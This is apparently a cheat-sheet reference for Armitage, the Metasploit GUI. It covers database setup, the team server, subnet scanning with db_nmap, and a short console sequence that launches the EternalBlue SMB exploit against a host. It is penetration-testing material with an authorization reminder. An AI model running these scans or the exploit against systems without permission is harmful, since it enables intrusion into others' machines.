# Introduction

+ Armitage is a graphical cyber-attack management tool that front-ends Metasploit.
+ It visualizes targets, recommends exploits, and exposes the Metasploit framework through point-and-click workflows.
+ Runs via a team server, allowing multiple operators to share one Metasploit session.
+ Includes Cortana, a scripting language for automating attacks and building custom red team bots.

# Commands

1. **Initialize the Metasploit database (required before first run):**
```bash
$ msfdb init
```

2. **Launch the Armitage GUI:**
```bash
$ armitage
```
+ Connect dialog: accept defaults (host 127.0.0.1, port 55253), name the connection, then Connect.

3. **Start the Armitage team server manually:**
```bash
$ cd /usr/share/armitage
$ ./teamserver 192.168.1.10 password
```
+ Other operators point clients at this IP with the shared password.

4. **Scan a subnet for live hosts from inside the GUI:**
```bash
$ db_nmap -sV -T4 192.168.1.0/24
```
+ Hosts appear on the canvas; right-click a host for Attacks > Find Attacks.

5. **Run a quick exploit chain check via the console:**
```bash
$ use exploit/windows/smb/ms17_010_eternalblue
$ set RHOSTS 192.168.1.50
$ exploit
```

## Options

+ `-h` for the team server help output.
+ Armitage GUI: Hosts menu > Nmap Scan for enumerate/quick scans.
+ Attacks menu > Find Attacks builds a matched exploit list per host.
+ Workspaces tab switches between canvas, graph, and session shell views.

## Notes

+ Authorization: only use Armitage against systems you own or have explicit written permission to test.
+ Armitage needs Metasploit and a running PostgreSQL database; run `msfdb init` before connecting.
+ Install on Kali: `apt install armitage` (Metasploit usually already present on Kali).
+ On Arch: `pacman -S metasploit` then build Armitage from source (`yay -S armitage` from AUR).
+ If the GUI hangs at "connecting", re-run `msfdb init` and check the team server port in `/usr/share/armitage/connect.conf`.
